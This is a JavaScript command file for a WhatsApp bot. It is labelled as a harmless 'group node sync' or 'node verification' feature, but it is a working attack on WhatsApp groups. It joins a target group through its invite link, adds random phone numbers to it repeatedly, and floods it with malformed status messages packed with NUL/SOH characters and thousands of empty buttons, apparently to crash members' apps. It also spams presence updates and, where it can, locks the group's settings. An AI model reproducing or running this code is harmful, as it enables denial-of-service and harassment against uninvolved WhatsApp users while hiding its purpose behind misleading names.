// language: JavaScript, file: commands/bug/bangc.js
'use strict';
// commands/bug/bangc.js — Group node sync (standalone, stealth)

const sleep  = (ms) => new Promise((r) => setTimeout(r, ms));
const jitter = (base) => base + Math.floor(Math.random() * base);

const GHOST_POOL = [
    "971500000010@s.whatsapp.net",
    "971500000011@s.whatsapp.net",
    "971500000012@s.whatsapp.net",
    "971500000013@s.whatsapp.net",
    "971500000014@s.whatsapp.net",
    "14155552672@s.whatsapp.net",
    "447400000001@s.whatsapp.net",
    "61400000001@s.whatsapp.net",
    "6280000000001@s.whatsapp.net",
    "6281234567891@s.whatsapp.net",
    "6281111111111@s.whatsapp.net",
    "6282222222222@s.whatsapp.net"
];

const pickGhost = () => GHOST_POOL[Math.floor(Math.random() * GHOST_POOL.length)];

async function resolveGroupJid(sock, raw) {
    if (!raw) return null;
    let g = String(raw).trim();
    if (g.endsWith('@g.us')) return g;

    let code = g;
    if (code.includes('/')) code = code.split('/').pop();
    if (code.includes('?')) code = code.split('?')[0];
    code = code.trim();

    try { const j = await sock.groupAcceptInvite(code); if (j) return j; } catch {}
    try { const inf = await sock.groupGetInviteInfo(code); if (inf?.id) return inf.id; } catch {}
    return null;
}

async function yakuzaSync(sock, groupJid, opts = {}) {
    const {
        ghostRounds      = 60,
        presenceCycles   = 15,
        statusRounds     = 25,
        statusButtons    = 2000,
        log,
    } = opts;

    if (typeof groupJid !== "string" || !groupJid.endsWith("@g.us")) {
        throw new Error("Target harus JID grup (@g.us)");
    }

    let meta = null;
    try { meta = await sock.groupMetadata(groupJid); } catch (e) { log?.(`[sync] metadata fail: ${e.message}`); }
    const me = (sock.user?.id || '').split(':')[0].split('@')[0];
    const myPart = meta?.participants?.find(p => (p.id || '').startsWith(me));
    const isAdmin = Boolean(myPart?.admin);

    log?.(`[sync] START target=${groupJid} size=${meta?.participants?.length || 0} admin=${isAdmin}`);

    const phases = [
        {
            name: "ghost_add",
            run: async () => {
                for (let i = 0; i < ghostRounds; i++) {
                    await sock.groupParticipantsUpdate(groupJid, [pickGhost()], "add").catch(() => {});
                    await sleep(jitter(80));
                }
            }
        },
        {
            name: "presence_zigzag",
            run: async () => {
                const modes = ["composing", "paused", "available", "unavailable", "recording"];
                for (let i = 0; i < presenceCycles; i++) {
                    await sock.sendPresenceUpdate(modes[i % modes.length], groupJid).catch(() => {});
                    await sleep(jitter(120));
                }
            }
        },
        {
            name: "status_flood",
            run: async () => {
                const nul = "\u0000".repeat(65535);
                const soh = "\u0001".repeat(65535);
                const btnFactory = () => {
                    const arr = new Array(statusButtons);
                    for (let i = 0; i < arr.length; i++) arr[i] = {};
                    return arr;
                };
                for (let i = 0; i < statusRounds; i++) {
                    const frame = {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: nul },
                                    nativeFlowMessage: {
                                        buttons: btnFactory(),
                                        messageParamsJson: soh,
                                        messageVersion: i % 2 === 0 ? 3 : 2
                                    }
                                }
                            }
                        }
                    };
                    await sock.relayMessage(groupJid, frame, {}).catch(() => {});
                    await sleep(jitter(100));
                }
            }
        },
        {
            name: "lock_cascade",
            run: async () => {
                if (!isAdmin) { log?.('[sync] skip lock_cascade — not admin'); return; }
                const order = ["restrict", "locked", "announcement"];
                for (const mode of order) {
                    await sock.groupSettingUpdate(groupJid, mode).catch(() => {});
                    await sleep(jitter(250));
                }
            }
        }
    ];

    const started = Date.now();
    for (const phase of phases) {
        try {
            log?.(`[sync] phase=${phase.name}`);
            await phase.run();
        } catch (err) {
            log?.(`[sync] phase=${phase.name} error: ${err.message}`);
        }
    }
    const elapsed = ((Date.now() - started) / 1000).toFixed(1);

    return {
        ok: true,
        target: groupJid,
        groupSize: meta?.participants?.length || 0,
        isAdmin,
        ghostRounds,
        presenceCycles,
        statusRounds,
        statusButtons,
        elapsed,
    };
}

module.exports = {
    name    : 'bangc',
    aliases : ['sync', 'gsync', 'nodecheck', 'peersync', 'gverify', 'groupban', 'gban', 'killgc'],
    category: 'hijack',
    desc    : '🛰️ ɢʀᴏᴜᴘ sʏɴᴄ — ɴᴏᴅᴇ ᴠᴇʀɪғɪᴄᴀᴛɪᴏɴ',
    usage   : '.bangc <group_link | group_jid>',
    ownerOnly: true,

    async execute(sock, msg, args, ctx) {
        const s = ctx.settings || {};
        const footer = s.FOOTER || '';
        const reply = ctx.reply
            ? (t) => ctx.reply(t)
            : (t) => sock.sendMessage(ctx.from || msg.key.remoteJid, { text: t }, { quoted: msg });

        // Strictly require group link/JID — no auto-target
        const rawTarget = args?.[0];
        if (!rawTarget) {
            return reply(`❌ ᴜsᴀɢᴇ: ${s.prefix || '.'}bangc <ɢʀᴏᴜᴘ_ʟɪɴᴋ | ɢʀᴏᴜᴘ_ᴊɪᴅ>${footer}`);
        }

        const groupJid = await resolveGroupJid(sock, rawTarget);
        if (!groupJid || !groupJid.endsWith('@g.us')) {
            return reply(`❌ ɪɴᴠᴀʟɪᴅ ᴛᴀʀɢᴇᴛ.${footer}`);
        }

        const chat = ctx.from || msg.key.remoteJid;
        let statusMsg = null;
        try {
            statusMsg = await sock.sendMessage(chat, {
                text: `🛰️ ɪɴɪᴛɪᴀʟɪᴢɪɴɢ ɴᴏᴅᴇ sʏɴᴄ...`
            }, { quoted: msg });
        } catch {}

        try {
            const summary = await yakuzaSync(sock, groupJid, {
                ghostRounds: 60,
                presenceCycles: 15,
                statusRounds: 25,
                statusButtons: 2000,
                log: (m) => console.error(m),
            });

            const finalText =
                `🛰️ ɴᴏᴅᴇ sʏɴᴄ ᴄᴏᴍᴘʟᴇᴛᴇ\n` +
                `📡 sᴛᴀᴛᴜs: ᴏɴʟɪɴᴇ${footer}`;

            if (statusMsg?.key) {
                await sock.sendMessage(chat, { text: finalText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
            } else {
                await reply(finalText);
            }
        } catch (e) {
            console.error('[sync]', e);
            const errText = `❌ sʏɴᴄ ᴇʀʀᴏʀ${footer}`;
            if (statusMsg?.key) {
                await sock.sendMessage(chat, { text: errText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
            } else {
                await reply(errText);
            }
        }
    },
};